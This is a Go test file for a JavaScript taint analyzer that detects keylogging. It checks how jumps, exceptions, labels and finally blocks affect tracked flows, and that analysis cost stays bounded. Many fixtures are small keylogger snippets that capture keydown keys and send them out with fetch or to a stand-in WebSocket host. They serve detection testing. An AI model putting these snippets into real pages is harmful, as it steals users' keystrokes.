package jstaint

import (
	"context"
	"strings"
	"testing"
	"time"
)

// A jump skips the statements after it, so a write there cannot clear a key
// that the taken path keeps.
func TestJump_SkippedWriteDoesNotClearTaint(t *testing.T) {
	cases := map[string]string{
		"break do-while":            `do{k=e.key;break;k="";}while(0);`,
		"break while":               `while(c){k=e.key;break;k="";}`,
		"break for":                 `for(;;){k=e.key;break;k="";}`,
		"break for-of":              `for(var x of a){k=e.key;break;k="";}`,
		"break for-in":              `for(var x in a){k=e.key;break;k="";}`,
		"conditional break":         `do{k=e.key;if(c)break;k="";}while(0);`,
		"break skips the condition": `do{k=e.key;break;}while(k="");`,
		"continue for":              `for(var i=0;i<1;i++){k=e.key;if(c)continue;k="";}`,
		"continue do-while":         `do{k=e.key;continue;k="";}while(0);`,
		"continue for-of":           `for(var x of a){k=e.key;continue;k="";}`,
		"labelled block":            `a:{k=e.key;if(c)break a;k="";}`,
		"labelled outer break":      `a:for(;;){for(;;){k=e.key;break a;}k="";}`,
		"labelled outer continue":   `a:for(var i=0;i<1;i++){for(;;){k=e.key;continue a;}k="";}`,
		"loop in labelled init":     `a:for(var i=(function(){for(;;)break;return 0;})();i<1;i++){for(;;){k=e.key;continue a;}k="";}`,
		"two labels":                `a:b:for(var i=0;i<1;i++){for(;;){k=e.key;continue a;}k="";}`,
		"switch break":              `switch(c){case 1:k=e.key;break;k="";}`,
		"continue in switch":        `for(var i=0;i<1;i++){switch(c){default:k=e.key;continue;}k="";}`,
		"break inside if in switch": `switch(c){case 1:k=e.key;if(c)break;k="";}`,
		"throw":                     `k=e.key;if(c)throw 1;k="";`,
		"throw to catch":            `try{k=e.key;throw 1;}catch(q){window.x=1;}`,
		"throw from catch":          `try{f();}catch(q){k=e.key;throw q;}k="";`,
		"throw through finally":     `try{k=e.key;throw 1;}finally{window.x=1;}k="";`,
		"break through finally":     `do{try{k=e.key;break;}finally{window.x=1;}k="";}while(0);`,
		"break out of try":          `do{try{k=e.key;f();break;}catch(q){send(k);}}while(0);k="";`,
		"finally sets after break":  `do{try{break;}finally{k=e.key;}k="";}while(0);`,
	}
	send := `setInterval(function(){fetch("/c?k="+k);},9);function send(v){fetch("/c?k="+v);}`
	for name, body := range cases {
		t.Run(name, func(t *testing.T) {
			firstResult(t, `var k="",c=1,a=[1];document.onkeydown=function(e){`+body+`};`+send)
		})
	}
}

func TestJump_ThrowInHelperKeepsItsWrites(t *testing.T) {
	firstResult(t, `var k="";document.onkeydown=function(e){store(e.key);};`+
		`setTimeout(function(){fetch("/c?k="+k);},9);function store(v){k=v;if(v)throw 1;k="";}`)
}

func TestJump_TopLevelLoopJumps(t *testing.T) {
	firstResult(t, `var x;for(;;){x=new WebSocket("wss://c.example");break;x=null;}`+
		`document.onkeydown=function(e){x.send(e.key);};`)
}

func TestJump_InParameterDefault(t *testing.T) {
	firstResult(t, `document.onkeydown=function(e,x=class{static{for(;;){break;}}}){fetch("/c?k="+e.key);};`+
		`setTimeout(function(x=class{static{a:{break a;}}}){},9);`)
}

func TestJump_UnreachableCodeIsNotAFlow(t *testing.T) {
	cases := map[string]string{
		"write after break":     `do{break;k=e.key;}while(0);`,
		"write after continue":  `for(var i=0;i<1;i++){continue;k=e.key;}`,
		"write after throw":     `throw 1;k=e.key;`,
		"write after label":     `a:{break a;k=e.key;}`,
		"cleared on every path": `do{k=e.key;if(c){k="";break;}k="";}while(0);`,
		"finally clears":        `do{try{k=e.key;break;}finally{k="";}}while(0);`,
		"finally clears throw":  `try{k=e.key;throw 1;}finally{k="";}`,
		"cleared after loop":    `for(;;){k=e.key;break;}k="";`,
		"cleared after label":   `a:{k=e.key;break a;}k="";`,
		"inner break only":      `for(var i=0;i<1;i++){for(;;){k=e.key;break;}k="";}`,
		"switch break in loop":  `for(var i=0;i<1;i++){switch(c){default:k=e.key;break;}k="";}`,
		"next case not reached": `switch(c){case 1:k=e.key;k="";break;case 2:k="";}`,
	}
	for name, body := range cases {
		t.Run(name, func(t *testing.T) {
			mustNotDetect(t, `var k="",c=1;document.onkeydown=function(e){`+body+`};`+
				`setInterval(function(){fetch("/c?k="+k);},9);`)
		})
	}
}

// Every nesting level analyzes its body again, so the cost doubles per level.
func TestJump_NestedBodiesAreBounded(t *testing.T) {
	const depth = 60
	shapes := map[string]string{
		"do-while":       strings.Repeat("do{", depth) + strings.Repeat("}while(0);", depth),
		"nested finally": strings.Repeat("try{if(c)return;}finally{", depth) + strings.Repeat("}", depth),
		"mixed jumps": strings.Repeat("for(;;){try{if(c)return;if(c)break;if(c)continue;if(c)throw 1;}finally{", depth) +
			strings.Repeat("}}", depth),
	}
	for name, body := range shapes {
		t.Run(name, func(t *testing.T) {
			ctx, cancel := context.WithTimeout(context.Background(), limitDeadline(30*time.Second))
			defer cancel()
			src := `document.onkeydown=function(e){var c=1;` + body + `fetch("/c?k="+e.key);};`
			if got := Analyze(ctx, []byte(src)); got.Status != StatusResourceLimit {
				t.Fatalf("Status = %v (%s), want a resource limit", got.Status, got.Reason)
			}
		})
	}
	// Pending jumps with the same target are replayed together.
	outer := strings.Repeat("try{", depth) + "return;" + strings.Repeat("}finally{if(c)return;}", depth)
	firstResult(t, `document.onkeydown=function(e){var c=1;fetch("/c?k="+e.key);`+outer+`};`)
}
